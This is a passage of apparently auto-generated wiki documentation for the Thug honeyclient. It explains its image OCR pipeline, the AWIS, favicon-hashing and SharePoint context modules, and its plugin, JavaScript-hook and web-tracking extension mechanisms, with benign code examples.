    tess --> |"result non-empty"| classify["ImageClassifier.classify(url, ocr_result)"]
```

Sources: [thug/DOM/MIMEHandler.py:311-356]()

### `handle_image(url, content)`

[thug/DOM/MIMEHandler.py:311-333]()

The top-level handler for all raster image MIME types. It enforces three guards before processing:

1. `log.ThugOpts.image_processing` must be `True`
2. At least one of `image_ocr_enabled` or `image_hook_enabled` must be `True`
3. `len(content) >= MIN_IMG_FILE_SIZE` (32 bytes)

If all guards pass, it calls `perform_ocr_analysis` (when `image_ocr_enabled`) and/or the PyHook `handle_image_hook` (when `image_hook_enabled`).

### `perform_ocr_analysis(url, content)`

[thug/DOM/MIMEHandler.py:347-356]()

Wraps `content` bytes in a `BytesIO` buffer and opens it with `PIL.Image.open()`. Calls `do_perform_ocr_analysis(url, img)`. If that attempt fails, retries with `img.convert()` to handle palette or unusual color-mode images.

### `do_perform_ocr_analysis(url, img)`

[thug/DOM/MIMEHandler.py:335-345]()

The innermost OCR worker:

1. Calls `pytesseract.image_to_string(img)` to extract text.
2. If the result is non-empty:
   - Calls `log.ThugLogging.log_image_ocr(url, ocr_result)` to persist the extracted text.
   - Calls `log.ImageClassifier.classify(url, ocr_result)` to run YARA rules against the OCR output.

This means image content is subject to the same YARA-based classification pipeline as HTML, JavaScript, and URL content. See [6](#6) for details on the classifier system.

### ThugAPI Controls

| Method | Effect |
|---|---|
| `set_image_processing()` | Enables `ThugOpts.image_processing` |
| `reset_image_processing()` | Disables `ThugOpts.image_processing` |
| `get_image_processing()` | Returns current value |

These are exercised in [tests/functional/test_image_processing.py:13-16]().

---

## PyHooks for Image Processing

[thug/DOM/MIMEHandler.py:241-258]()

`MIMEHandler` supports a user-defined hook for custom image processing via the PyHooks mechanism. The hook is registered under the key `("MIMEHandler", "handle_image")`.

When `init_pyhooks()` runs (lazily, on the first `get_handler()` call), it checks `log.PyHooks` for a `MIMEHandler` entry. If `handle_image_hook` is found, it is bound as a method on the `MIMEHandler` instance and `self.image_hook_enabled` is set to `True`.

The hook receives a tuple `(url, content)` as its argument.

**Example registration (from test):**

```python
thug.register_pyhook("MIMEHandler", "handle_image", self.handle_image_hook)
```

[tests/functional/test_image_processing.py:17]()

When `image_hook_enabled` is `True`, `handle_image()` calls the hook unconditionally, independently of whether OCR is also enabled. Both OCR and the hook can run on the same image.

For more on the PyHooks system, see [9](#9).

---

## Interaction Between the Two Subsystems

The screenshot and OCR subsystems are independent:

- **Screenshot** operates at the `text/html` level, capturing the rendered state of the page.
- **OCR** operates on individual image files downloaded during page analysis, extracting text embedded within raster images.

They do not call each other. Both ultimately dispatch to `ThugLogging`, but through different logging methods (`log_screenshot` vs. `log_image_ocr`).

```mermaid
flowchart LR
    subgraph "text/html response"
        SS["Screenshot.run()"] --> |"weasyprint PDF"| LS["ThugLogging.log_screenshot"]
    end

    subgraph "image/* response"
        MH["MIMEHandler.handle_image()"] --> |"OCR text"| LO["ThugLogging.log_image_ocr"]
        MH --> |"OCR text"| IC["ImageClassifier.classify"]
        MH --> |"raw bytes"| HK["handle_image_hook (PyHook)"]
    end
```

Sources: [thug/Analysis/screenshot/Screenshot.py:21-50](), [thug/DOM/MIMEHandler.py:311-333](), [thug/DOM/MIMEHandler.py:335-356]()

---

## Dependency and Feature Matrix

| Feature | Required Library | Install Extra | Guard Flag | ThugOpts Flag |
|---|---|---|---|---|
| Screenshot | `weasyprint` | `image` | `WEASYPRINT_MODULE` | `ThugOpts.screenshot` |
| Image OCR | `Pillow`, `pytesseract` | `image` | `OCR_ENABLED` | `ThugOpts.image_processing` |
| Favicon hashing | `Pillow`, `dhash` | `image` | — | — |

Both screenshot and OCR are part of the `image` optional dependency group defined in `pyproject.toml`. If the group is not installed, both subsystems disable at import time and emit no errors during analysis. See [2.1](#2.1) for installation details.

---

# Page: Web Intelligence Modules

# Web Intelligence Modules

<details>
<summary>Relevant source files</summary>

The following files were used as context for generating this wiki page:

- [.gitattributes](.gitattributes)
- [docs/Makefile](docs/Makefile)
- [docs/make.bat](docs/make.bat)
- [docs/source/_static/.gitignore](docs/source/_static/.gitignore)
- [docs/source/configuration.rst](docs/source/configuration.rst)
- [docs/source/docker.rst](docs/source/docker.rst)
- [docs/source/index.rst](docs/source/index.rst)
- [docs/source/intro.rst](docs/source/intro.rst)
- [docs/source/jshooks.rst](docs/source/jshooks.rst)
- [docs/source/logging.rst](docs/source/logging.rst)
- [docs/source/plugins.rst](docs/source/plugins.rst)
- [docs/source/usage.rst](docs/source/usage.rst)
- [thug/Analysis/awis/AWIS.py](thug/Analysis/awis/AWIS.py)
- [thug/Analysis/awis/__init__.py](thug/Analysis/awis/__init__.py)
- [thug/Analysis/context/ContextAnalyzer.py](thug/Analysis/context/ContextAnalyzer.py)
- [thug/Analysis/context/__init__.py](thug/Analysis/context/__init__.py)
- [thug/Analysis/favicon/Favicon.py](thug/Analysis/favicon/Favicon.py)
- [thug/Analysis/favicon/__init__.py](thug/Analysis/favicon/__init__.py)
- [thug/Analysis/honeyagent/HoneyAgent.py](thug/Analysis/honeyagent/HoneyAgent.py)
- [thug/Analysis/screenshot/Screenshot.py](thug/Analysis/screenshot/Screenshot.py)
- [thug/Analysis/shellcode/Shellcode.py](thug/Analysis/shellcode/Shellcode.py)

</details>



This page documents three supplementary analysis modules that gather contextual intelligence about analyzed pages and domains: the **AWIS** (Alexa Web Information Service) domain query module, the **Favicon** perceptual hashing module, and the **ContextAnalyzer** environment-probe module. These are part of the broader Analysis Modules layer described in page [8](8). For screenshot generation and image OCR, see [8.3](8.3); for shellcode emulation, see [8.1](8.1).

All three modules live under `thug/Analysis/` and interact with the rest of the engine via the global `log` logger object, accessing `log.ThugOpts`, `log.ThugLogging`, and in the case of ContextAnalyzer, a DOM `Window` object.

---

## AWIS — Alexa Web Information Service

**File:** `thug/Analysis/awis/AWIS.py`  
**Class:** `AWIS`

The `AWIS` class queries the Alexa Web Information Service API for domain-level intelligence about each URL encountered during analysis. It extracts traffic rank, inbound link count, site title, description, creation date, and adult-content classification.

### Configuration

AWIS requires both the `myawis` Python package and a valid set of API credentials. If `myawis` cannot be imported, `self.enabled` is set to `False` at construction time and all queries silently return empty results.

[thug/Analysis/awis/AWIS.py:9-14]()

The `__init_awis` method reads `thug.conf` from `log.configuration_path` and looks for the `[awis]` section:

[thug/Analysis/awis/AWIS.py:24-44]()

| `thug.conf` key | Description |
|---|---|
| `enable` | Boolean; must be `true` to activate queries |
| `apikey` | Alexa API access key |
| `secretkey` | Alexa API secret key |

Additionally, the runtime flag `log.ThugOpts.awis` (set via CLI option `-E` / `--awis`) must be `True` for any query to proceed. This means AWIS can be configured as ready but still disabled at runtime without changing `thug.conf`.

### Query Flow

The `query(url)` method is the only public interface:

[thug/Analysis/awis/AWIS.py:57-120]()

**Diagram: AWIS.query execution path**

```mermaid
flowchart TD
    CALL["AWIS.query(url)"]
    CHK1{"log.ThugOpts.awis\nenabled?"}
    CHK2{"self.enabled\n(myawis present +\nconfig loaded)?"}
    PARSE["urlparse(url)\nextract hostname"]
    API["awis_api.urlinfo(hostname)\nmyawis.CallAwis"]
    TD["TrafficData\n→ SiteRank"]
    CD["ContentData\n→ LinksInCount"]
    SD["SiteData\n→ SiteTitle\n→ SiteDescription\n→ OnlineSince"]
    AC["AdultContent"]
    RET["return result dict"]
    EMPTY["return {}"]

    CALL --> CHK1
    CHK1 -->|"No"| EMPTY
    CHK1 -->|"Yes"| CHK2
    CHK2 -->|"No"| EMPTY
    CHK2 -->|"Yes"| PARSE
    PARSE --> API
    API --> TD
    API --> CD
    CD --> SD
    API --> AC
    TD --> RET
    CD --> RET
    SD --> RET
    AC --> RET
```

Sources: `thug/Analysis/awis/AWIS.py`

### Extracted Fields

The `query` method returns a dictionary with the following keys when data is available:

| Key | Source XML element | Description |
|---|---|---|
| `url` | — | The input URL |
| `hostname` | — | Parsed hostname |
| `SiteRank` | `TrafficData/Rank` | Alexa global traffic rank |
| `LinksInCount` | `ContentData/LinksInCount` | Number of external sites linking in |
| `SiteTitle` | `ContentData/SiteData/Title` | Page title registered with Alexa |
| `SiteDescription` | `ContentData/SiteData/Description` | Alexa site description |
| `OnlineSince` | `ContentData/SiteData/OnlineSince` | Domain registration date |
| `AdultContent` | `ContentData/AdultContent` | Adult content flag |

Missing XML elements produce an empty string rather than raising an error.

### Lazy API Initialization

The `awis_api` property lazily constructs a `myawis.CallAwis` instance on first use, storing it in `self._awis_api`:

[thug/Analysis/awis/AWIS.py:46-55]()

This avoids making network connections at construction time and means the API object is only created if an actual query is executed.

### Logging

The `AWIS.query` result dict is passed upstream to `ThugLogging`, which stores it in the `awis` MongoDB collection and includes it in the JSON log under the `"awis"` key. Log entries are also emitted at `WARNING` level for each field during the query itself.

---

## Favicon — Perceptual Hashing

**File:** `thug/Analysis/favicon/Favicon.py`  
**Class:** `Favicon`

The `Favicon` class computes a perceptual difference hash (dhash) of a favicon image. The dhash is a compact fingerprint that can be used to identify and compare site favicons even across minor visual variations.

### Implementation

The class has a single static method:

[thug/Analysis/favicon/Favicon.py:8-17]()

The computation proceeds as:

1. Wrap the raw favicon bytes in a `io.BytesIO` buffer.
2. Open it as a `PIL.Image`.
3. Compute row and column difference hashes via `dhash.dhash_row_col(image)`.
4. Format as a hex string via `dhash.format_hex(row, col)`.
5. Return the hex string, or `None` if any exception occurs.

**Diagram: Favicon.eval_dhash data flow**

```mermaid
flowchart LR
    BYTES["favicon bytes\n(raw binary)"]
    BIO["io.BytesIO"]
    IMG["PIL.Image.open()"]
    DH["dhash.dhash_row_col(image)\n→ row, col"]
    FMT["dhash.format_hex(row, col)"]
    OUT["hex dhash string\ne.g. 'a1b2c3d4...'"]
    ERR["return None"]

    BYTES --> BIO --> IMG --> DH --> FMT --> OUT
    IMG -.->|"Exception"| ERR
```

Sources: `thug/Analysis/favicon/Favicon.py`

### Dependencies

| Library | Role |
|---|---|
| `dhash` | Computes perceptual difference hash values |
| `PIL` (Pillow) | Decodes image formats into a format usable by dhash |

### Logging

The dhash result is passed to `log.ThugLogging.log_favicon(url, dhash)`, which stores it in the MongoDB `favicons` collection:

```
{
    "analysis_id": <analysis id>,
    "url_id":      <url object id>,
    "dhash":       "<hex dhash string>"
}
```

It is also included in the `"favicons"` list of the JSON log report.

---

## ContextAnalyzer — Environment-Specific Checks

**File:** `thug/Analysis/context/ContextAnalyzer.py`  
**Class:** `ContextAnalyzer`

`ContextAnalyzer` performs checks that inspect the JavaScript execution environment (the DOM `Window` object) for signals indicating specific platform contexts. The current implementation targets SharePoint deployments, but the class is designed to be extended with additional environment-specific checks.

### Check Registration Pattern

At construction time, `__init_checks` uses `inspect.getmembers` to discover all methods whose names start with `context_analyzer_check`:

[thug/Analysis/context/ContextAnalyzer.py:28-35]()

Any method following that naming convention is automatically added to `self.checks` and will be invoked by `analyze`. This means adding a new check requires only adding a method with the correct prefix — no registration call is needed.

### analyze Method

[thug/Analysis/context/ContextAnalyzer.py:46-48]()

`analyze(window)` iterates over `self.checks` and calls each with the `window` argument. This is called during DOM traversal, passing the active `Window` instance.

### SharePoint Anonymous User Check

The only currently implemented check is `context_analyzer_check_sharepoint_is_anonymous_user`:

[thug/Analysis/context/ContextAnalyzer.py:37-44]()

This check reads `window._spPageContextInfo`, a JavaScript object that SharePoint injects into page context. If the object exists and contains the key `"isAnonymousGuestUser"`, the check fires a classifier event via `log.ThugLogging.log_classifier("sharepoint", log.ThugLogging.url, "SharePointAnonymousGuestUser")`.

**Diagram: ContextAnalyzer check discovery and dispatch**

```mermaid
flowchart TD
    INIT["ContextAnalyzer.__init__()"]
    DISC["__init_checks()\ninspect.getmembers(self)"]
    FILTER["filter: name.startswith\n'context_analyzer_check'"]
    CHECKS["self.checks list"]
    ANA["ContextAnalyzer.analyze(window)"]
    SP["context_analyzer_check_sharepoint\n_is_anonymous_user(window)"]
    ATTR["getattr(window, '_spPageContextInfo')"]
    KEY["'isAnonymousGuestUser' in\nspPageContextInfo"]
    LOG["log.ThugLogging.log_classifier\n('sharepoint', url,\n'SharePointAnonymousGuestUser')"]
    NOOP["no-op"]

    INIT --> DISC --> FILTER --> CHECKS
    ANA --> SP
    SP --> ATTR --> KEY
    KEY -->|"Yes"| LOG
    KEY -->|"No"| NOOP
```

Sources: `thug/Analysis/context/ContextAnalyzer.py`

---

## Module Summary and Relationships

**Diagram: Web Intelligence Modules within the Analysis Pipeline**

```mermaid
flowchart TD
    DFT["DFT\nDOM traversal engine"]
    WIN["Window\nJS global context"]

    AWISMOD["AWIS.query(url)\nthug/Analysis/awis/AWIS.py"]
    FAVMOD["Favicon.eval_dhash(bytes)\nthug/Analysis/favicon/Favicon.py"]
    CTXMOD["ContextAnalyzer.analyze(window)\nthug/Analysis/context/ContextAnalyzer.py"]

    TL["ThugLogging\norchestrator"]
    AWISLOG["log_awis()\n→ awis collection"]
    FAVLOG["log_favicon(url, dhash)\n→ favicons collection"]
    CLSLOG["log_classifier('sharepoint',...)\n→ classifiers collection"]

    DFT -->|"per URL"| AWISMOD
    DFT -->|"favicon fetched"| FAVMOD
    DFT -->|"after page eval"| CTXMOD
    WIN --> CTXMOD

    AWISMOD --> TL --> AWISLOG
    FAVMOD --> TL --> FAVLOG
    CTXMOD --> TL --> CLSLOG

    MYAWIS["myawis.CallAwis\nexternal library"]
    DHASH["dhash + PIL\nexternal libraries"]
    INSPECT["inspect.getmembers\ncheck auto-discovery"]

    AWISMOD --> MYAWIS
    FAVMOD --> DHASH
    CTXMOD --> INSPECT
```

Sources: `thug/Analysis/awis/AWIS.py`, `thug/Analysis/favicon/Favicon.py`, `thug/Analysis/context/ContextAnalyzer.py`

### Quick Reference

| Module | Class | Trigger | Opt-in mechanism | Output |
|---|---|---|---|---|
| AWIS | `AWIS` | Per-URL during analysis | `-E` CLI flag + `[awis] enable=true` in `thug.conf` | `awis` log collection |
| Favicon | `Favicon` | When a favicon is fetched | Image processing must be active | `favicons` log collection |
| ContextAnalyzer | `ContextAnalyzer` | After DOM/JS evaluation per window | Always active | `classifiers` log entry |

### Enabling AWIS

To activate AWIS queries, two conditions must be met simultaneously:

1. Add the following to `thug.conf`:

   ```ini
   [awis]
   enable:     true
   apikey:     <your Alexa API key>
   secretkey:  <your Alexa API secret>
   ```

2. Pass `-E` (or `--awis`) on the command line:

   ```
   thug -E http://example.com
   ```

If `myawis` is not installed, `AWIS.enabled` will be `False` regardless of configuration. See [2.2](2.2) for details on `thug.conf` path resolution and [2.3](2.3) for full CLI option documentation.

---

# Page: Extensibility

# Extensibility

<details>
<summary>Relevant source files</summary>

The following files were used as context for generating this wiki page:

- [.gitattributes](.gitattributes)
- [docs/Makefile](docs/Makefile)
- [docs/make.bat](docs/make.bat)
- [docs/source/_static/.gitignore](docs/source/_static/.gitignore)
- [docs/source/configuration.rst](docs/source/configuration.rst)
- [docs/source/docker.rst](docs/source/docker.rst)
- [docs/source/index.rst](docs/source/index.rst)
- [docs/source/intro.rst](docs/source/intro.rst)
- [docs/source/jshooks.rst](docs/source/jshooks.rst)
- [docs/source/logging.rst](docs/source/logging.rst)
- [docs/source/plugins.rst](docs/source/plugins.rst)
- [docs/source/usage.rst](docs/source/usage.rst)
- [thug/Analysis/awis/__init__.py](thug/Analysis/awis/__init__.py)
- [thug/DOM/JSInspector.py](thug/DOM/JSInspector.py)
- [thug/Magic/Magic.py](thug/Magic/Magic.py)
- [thug/Plugins/IPlugin.py](thug/Plugins/IPlugin.py)
- [thug/Plugins/ThugPlugins.py](thug/Plugins/ThugPlugins.py)
- [thug/Plugins/plugins/POST-TestPlugin-999/Handler.py](thug/Plugins/plugins/POST-TestPlugin-999/Handler.py)
- [thug/Plugins/plugins/POST-TestPlugin-999/__init__.py](thug/Plugins/plugins/POST-TestPlugin-999/__init__.py)
- [thug/Plugins/plugins/PRE-TestPlugin-999/Handler.py](thug/Plugins/plugins/PRE-TestPlugin-999/Handler.py)
- [thug/Plugins/plugins/PRE-TestPlugin-999/__init__.py](thug/Plugins/plugins/PRE-TestPlugin-999/__init__.py)
- [thug/WebTracking/Cookies.py](thug/WebTracking/Cookies.py)
- [thug/WebTracking/WebStorage.py](thug/WebTracking/WebStorage.py)
- [thug/WebTracking/WebTracking.py](thug/WebTracking/WebTracking.py)

</details>



This page introduces the three mechanisms by which Thug can be extended or modified without altering core engine code: the **Python plugin system** for pre/post-analysis hooks, **JavaScript hooks** for injecting code into the browser emulation context, and the **WebTracking inspection** system for monitoring client-side tracking operations at runtime.

- For the full plugin system reference, see [Plugin System](#9.1).
- For the JavaScript hooks reference, see [JavaScript Hooks](#9.2).
- For web tracking inspection details, see [Web Tracking Inspection](#9.3).
- For the `MIMEHandler` PyHooks extensibility pattern, see [MIME Content Handling](#5.3).

---

## Overview

Thug exposes three distinct extension points that operate at different phases and layers of analysis:

| Mechanism | Layer | When It Runs | Entry Point |
|---|---|---|---|
| Python Plugin System | Python | Before and after `analyze()` | `thug/Plugins/ThugPlugins.py` |
| JavaScript Hooks | JavaScript (V8) | During `JSEngine` context init | `thug/DOM/JSEngine.py` (hooks dir) |
| WebTracking Inspection | Python | On HTTP responses and storage ops | `thug/WebTracking/WebTracking.py` |
| JSInspector | Python / V8 | After every `ctxt.eval()` call | `thug/DOM/JSInspector.py` |

The plugin system and JS hooks are user-facing customization surfaces. `JSInspector` and `WebTracking` are built-in inspection layers that are always active (subject to configuration flags) and are not typically replaced — but they are described here because they define how Thug intercepts and surfaces dynamic content.

---

## Architecture

**Extensibility subsystems and their code anchors**

```mermaid
graph TD
    subgraph "Python Layer"
        TP["ThugPlugins\nthug/Plugins/ThugPlugins.py"]
        IP["IPlugin interface\nthug/Plugins/IPlugin.py"]
        H["Handler class\nplugins/PRE-*/Handler.py\nplugins/POST-*/Handler.py"]
        WT["WebTracking\nthug/WebTracking/WebTracking.py"]
        CK["Cookies\nthug/WebTracking/Cookies.py"]
        WS["WebStorage\nthug/WebTracking/WebStorage.py"]
    end

    subgraph "JavaScript Layer"
        JSE["JSEngine\nthug/DOM/JSEngine.py"]
        HOOKS["hooks directory\n/etc/thug/hooks/*.js"]
        JSI["JSInspector\nthug/DOM/JSInspector.py"]
    end

    subgraph "Analysis Lifecycle"
        PRE["PRE_ANALYSIS phase"]
        ANA["analyze() call"]
        POST["POST_ANALYSIS phase"]
    end

    PRE --> TP
    TP --> IP
    IP --> H
    ANA --> JSE
    JSE --> HOOKS
    ANA --> JSI
    JSI --> |"dump_eval()"| LOG1["JSClassifier + add_code_snippet"]
    JSI --> |"dump_write()"| LOG2["HTMLClassifier + add_code_snippet"]
    POST --> TP
    ANA --> WT
    WT --> CK
    WT --> WS
```

Sources: [thug/Plugins/ThugPlugins.py:40-115](), [thug/Plugins/IPlugin.py:22-31](), [thug/DOM/JSInspector.py:25-136](), [thug/WebTracking/WebTracking.py:27-54]()

---

## Python Plugin System

The plugin system is managed by the `ThugPlugins` class in [thug/Plugins/ThugPlugins.py:40-115](). It scans a plugins directory for subdirectories that follow a naming convention, dynamically imports the `Handler` module from each, verifies it against the `IPlugin` zope interface, and calls `run(thug, log)`.

### Directory Convention

Plugin directories must be placed in `PLUGINS_PATH` (set from `thug.__plugins_path__`, default `/etc/thug/plugins`) and named using this pattern:

```
[PHASE]-[PLUGIN_NAME]-[PRIORITY]
```

| Component | Values | Notes |
|---|---|---|
| `PHASE` | `PRE` or `POST` | Determines execution stage relative to `analyze()` |
| `PLUGIN_NAME` | any string | Used for logging only |
| `PRIORITY` | integer 1–999 | Optional; omitting assigns priority ≥ 1000 (low-priority) |

Examples from the source tree:

- `thug/Plugins/plugins/PRE-TestPlugin-999/`
- `thug/Plugins/plugins/POST-TestPlugin-999/`

### IPlugin Interface

The interface is defined in [thug/Plugins/IPlugin.py:22-31]():

```
class IPlugin(zope.interface.Interface):
    def run(thug, log):
        ...
```

Every `Handler` class must implement this interface and be decorated with `@implementer(IPlugin)`. The `ThugPlugins.run()` method verifies compliance using `verifyObject` before invoking `run()`.

**Minimal plugin implementation** (see [thug/Plugins/plugins/PRE-TestPlugin-999/Handler.py:24-28]()):

```
@implementer(IPlugin)
class Handler:
    def run(self, thug, log):
        log.debug(thug)
        log.debug(log)
```

### Execution Flow

**Plugin discovery and execution sequence**

```mermaid
sequenceDiagram
    participant "thug.py" as CLI
    participant "ThugPlugins" as TP
    participant "IPlugin verifier" as V
    participant "Handler.run()" as H

    CLI ->> TP: "ThugPlugins(PRE, self)()"
    TP ->> TP: "get_plugins(): scan PLUGINS_PATH"
    TP ->> TP: "sort by priority ascending"
    loop "for each plugin"
        TP ->> TP: "__import__(name.Handler)"
        TP ->> V: "verifyObject(IPlugin, handler)"
        V -->> TP: "OK or BrokenImplementation"
        TP ->> H: "p.run(thugObj, log)"
    end
    CLI ->> CLI: "p(args[0])  # analyze()"
    CLI ->> TP: "ThugPlugins(POST, self)()"
```

Sources: [thug/Plugins/ThugPlugins.py:67-115](), [thug/Plugins/IPlugin.py:22-31](), [thug/Plugins/plugins/PRE-TestPlugin-999/Handler.py:1-28]()

---

## JavaScript Hooks

JavaScript hooks are `.js` files placed in a hooks directory (default `/etc/thug/hooks`). During `JSEngine` context initialization, all files in this directory are loaded and evaluated in the V8 context **in alphabetical filename order** before any page script runs.

This allows hooks to:

- Override built-in JavaScript functions (e.g., `eval`, `document.write`)
- Wrap existing functions to inspect arguments
- Inject custom objects into the global scope

### Execution Order

Files are executed alphabetically. A recommended convention is to use numeric prefixes:

```
01-setup.js
02-override-eval.js
10-retire-checks.js
```

> Note: string sorting applies, so `10` sorts before `9`. Use zero-padded names (`09` vs `10`) when more than nine hooks are needed.

### Example: Wrapping `eval`

The following hook (placed at `/etc/thug/hooks/1-hook.js`) wraps the native `eval` to intercept its argument before delegating to the original:

```javascript
var saved_eval = this.eval;

this.eval = function() {
    alert("Hook me Captain Hook!");
    returnValue = saved_eval.apply(this, arguments);
    return returnValue;
}
```

The last-loaded hook file wins for any given function name. If `2-hook.js` also defines `eval`, it replaces `1-hook.js`'s definition.

Sources: [docs/source/jshooks.rst:1-137]()

---

## JSInspector: eval and document.write Interception

`JSInspector` is a built-in inspection layer that operates on every script execution. It is instantiated in the `Window` class for each call to `evalScript`, wrapping `ctxt.eval()` and capturing what was passed to `eval()` and `document.write()` from within the executing script.

### How It Works

**JSInspector execution and capture flow**

```mermaid
flowchart TD
    WI["Window.evalScript()"]
    JI["JSInspector(window, ctxt, script)"]
    RE["ctxt.eval(script)\nJSInspector.run()"]
    DE["dump_eval()\nread ctxt.locals[eval_symbol]"]
    DW["dump_write()\nread ctxt.locals[write_symbol]"]
    JSC["JSClassifier.classify(url, script)"]
    HTC["HTMLClassifier.classify(url, html)"]
    CS1["add_code_snippet(script, language=Javascript,\nrelationship=eval argument)"]
    CS2["add_code_snippet(html, language=HTML,\nrelationship=document.write argument)"]

    WI --> JI
    JI --> RE
    RE --> DE
    RE --> DW
    DE --> JSC
    DE --> CS1
    DW --> HTC
    DW --> CS2
```

The `eval_symbol` and `write_symbol` are JS variable names injected into the V8 context by Thug's internal `thug.js` script. When page JavaScript calls `eval(x)` or `document.write(x)`, the intercepting wrapper stores the argument value into those known variable names in `ctxt.locals`, which `JSInspector.dump_eval()` and `JSInspector.dump_write()` then read back in Python.

### Key Methods

| Method | Purpose |
|---|---|
| `run()` | Calls `ctxt.eval(script)`, then calls `dump()` |
| `dump_eval()` | Reads captured `eval` arguments from `ctxt.locals`, classifies them via `JSClassifier`, logs as code snippets |
| `dump_write()` | Reads captured `document.write` arguments from `ctxt.locals`, classifies via `HTMLClassifier`, logs as code snippets |
| `dump()` | Calls both `dump_eval()` and `dump_write()` |

Sources: [thug/DOM/JSInspector.py:25-136]()

---

## WebTracking Inspection

The `WebTracking` module monitors client-side tracking operations. It is activated via the `--web-tracking` CLI flag (`log.ThugOpts.web_tracking`). When enabled, it inspects:

1. **HTTP cookies** — expiration dates, domain attributes, path, secure flag
2. **Web storage** — `localStorage` and `sessionStorage` `setItem`, `removeItem`, and `clear` calls

### Class Hierarchy

```mermaid
graph TD
    WT["WebTracking\nthug/WebTracking/WebTracking.py"]
    CK["Cookies\nthug/WebTracking/Cookies.py"]
    WS["WebStorage\nthug/WebTracking/WebStorage.py"]
    HTTP["HTTPSession\n(calls inspect_response)"]
    DOM["W3C Storage objects\n(call inspect_storage_*)"]

    HTTP --> WT
    DOM --> WT
    WT --> CK
    WT --> WS
```

### WebTracking Methods

| Method | Triggered By | Delegates To |
|---|---|---|
| `inspect_response(response)` | `HTTPSession` after each fetch | `Cookies.inspect()` |
| `inspect_storage_setitem(storage, key, value)` | W3C `localStorage`/`sessionStorage` | `WebStorage.inspect_set_item()` |
| `inspect_storage_removeitem(storage, key)` | W3C storage `removeItem` | `WebStorage.inspect_remove_item()` |
| `inspect_storage_clear(storage)` | W3C storage `clear` | `WebStorage.inspect_clear()` |

### Cookie Attribute Checks

The `Cookies` class in [thug/WebTracking/Cookies.py:27-91]() inspects each cookie in an HTTP response for:

| Check | Warning Condition |
|---|---|
| Expiration | Cookie expires more than 365 days from now, or is already expired |
| Domain | `domain_initial_dot` set (cross-subdomain tracking) |
| Path | `path_specified` is set |
| Port | `port_specified` is set |
| Secure flag | `cookie.secure` is True |

All findings are emitted via `log.warning()` with a `[TRACKING]` prefix.

### Web Storage Checks

The `WebStorage` class in [thug/WebTracking/WebStorage.py:25-39]() logs all three storage operations at warning level with a `[TRACKING]` prefix, capturing the storage name, key, and value.

Sources: [thug/WebTracking/WebTracking.py:27-54](), [thug/WebTracking/Cookies.py:27-91](), [thug/WebTracking/WebStorage.py:25-39]()

---

## Summary: Extension Points by Use Case

| Goal | Mechanism | Where to Put Files |
|---|---|---|
| Run custom Python code before analysis (e.g., URL blacklist check) | PRE plugin | `/etc/thug/plugins/PRE-MyPlugin-1/Handler.py` |
| Run custom Python code after analysis (e.g., post-process logs) | POST plugin | `/etc/thug/plugins/POST-MyPlugin-1/Handler.py` |
| Override or wrap a JavaScript built-in | JS hook | `/etc/thug/hooks/01-myhook.js` |
| Scan JS libraries for known vulnerabilities | JS hook | `/etc/thug/hooks/01-retire.js` |
| Monitor cookies and web storage for tracking | WebTracking | Enable with `--web-tracking` flag |
| Intercept deobfuscated `eval` / `document.write` args | JSInspector | Built-in, always active |

---

# Page: Plugin System

# Plugin System

<details>
<summary>Relevant source files</summary>

The following files were used as context for generating this wiki page:

- [.gitattributes](.gitattributes)
- [docs/Makefile](docs/Makefile)
- [docs/make.bat](docs/make.bat)
- [docs/source/_static/.gitignore](docs/source/_static/.gitignore)
- [docs/source/configuration.rst](docs/source/configuration.rst)
- [docs/source/docker.rst](docs/source/docker.rst)
- [docs/source/index.rst](docs/source/index.rst)
- [docs/source/intro.rst](docs/source/intro.rst)
- [docs/source/jshooks.rst](docs/source/jshooks.rst)
- [docs/source/logging.rst](docs/source/logging.rst)
- [docs/source/plugins.rst](docs/source/plugins.rst)
- [docs/source/usage.rst](docs/source/usage.rst)
- [thug/Analysis/awis/__init__.py](thug/Analysis/awis/__init__.py)
- [thug/DOM/JSInspector.py](thug/DOM/JSInspector.py)
- [thug/Magic/Magic.py](thug/Magic/Magic.py)
- [thug/Plugins/IPlugin.py](thug/Plugins/IPlugin.py)
- [thug/Plugins/ThugPlugins.py](thug/Plugins/ThugPlugins.py)
- [thug/Plugins/plugins/POST-TestPlugin-999/Handler.py](thug/Plugins/plugins/POST-TestPlugin-999/Handler.py)
- [thug/Plugins/plugins/POST-TestPlugin-999/__init__.py](thug/Plugins/plugins/POST-TestPlugin-999/__init__.py)
- [thug/Plugins/plugins/PRE-TestPlugin-999/Handler.py](thug/Plugins/plugins/PRE-TestPlugin-999/Handler.py)
- [thug/Plugins/plugins/PRE-TestPlugin-999/__init__.py](thug/Plugins/plugins/PRE-TestPlugin-999/__init__.py)
- [thug/WebTracking/Cookies.py](thug/WebTracking/Cookies.py)
- [thug/WebTracking/WebStorage.py](thug/WebTracking/WebStorage.py)
- [thug/WebTracking/WebTracking.py](thug/WebTracking/WebTracking.py)

</details>



This page documents ThugPlugins — Thug's mechanism for executing custom Python code before and after the core analysis phase. It covers plugin discovery, the directory naming convention, the `IPlugin` interface contract, and execution ordering.

For information about JavaScript-level hooks (injecting JS code into the analysis context), see [JavaScript Hooks](#9.2). For the `MIMEHandler` extensibility mechanism, see [MIME Content Handling](#5.3).

---

## Overview

ThugPlugins provides two execution hooks: one before the analysis starts (PRE) and one after it completes (POST). This lets external code observe or modify Thug's state without touching the core engine.

The integration point in `thug/thug.py` is:

```python
ThugPlugins(PRE_ANALYSIS_PLUGINS, self)()
p(args[0])
ThugPlugins(POST_ANALYSIS_PLUGINS, self)()
```

Each `ThugPlugins(...)()` call scans a well-known directory, discovers matching plugin packages, loads them dynamically, verifies interface compliance, and calls `run()` on each handler in priority order.

Sources: [thug/Plugins/ThugPlugins.py:1-116](), [docs/source/plugins.rst:1-193]()

---

## Plugin Directory Layout

Plugins live in the directory referenced by `thug.__plugins_path__`. The default bundled test plugins are at `thug/Plugins/plugins/`. A system-wide plugin directory at `/etc/thug/plugins/` is also scanned.

Each plugin is a Python package (a directory containing `__init__.py`) with a required entry point file named `Handler.py`.

**Directory naming convention:**

```
[PHASE]-[PLUGIN_NAME]-[PRIORITY]
```

| Component | Values | Notes |
|---|---|---|
| `PHASE` | `PRE` or `POST` | Determines when the plugin runs |
| `PLUGIN_NAME` | Any string | Used in log output |
| `PRIORITY` | Integer 1–999 | Optional; omit for low-priority |

Directories that do not match the `[PHASE]-...` prefix for the current phase are silently ignored. A directory missing `Handler.py` is also skipped.

**Examples from the source tree:**

```
thug/Plugins/plugins/
├── PRE-TestPlugin-999/
│   ├── __init__.py
│   └── Handler.py
└── POST-TestPlugin-999/
    ├── __init__.py
    └── Handler.py
```

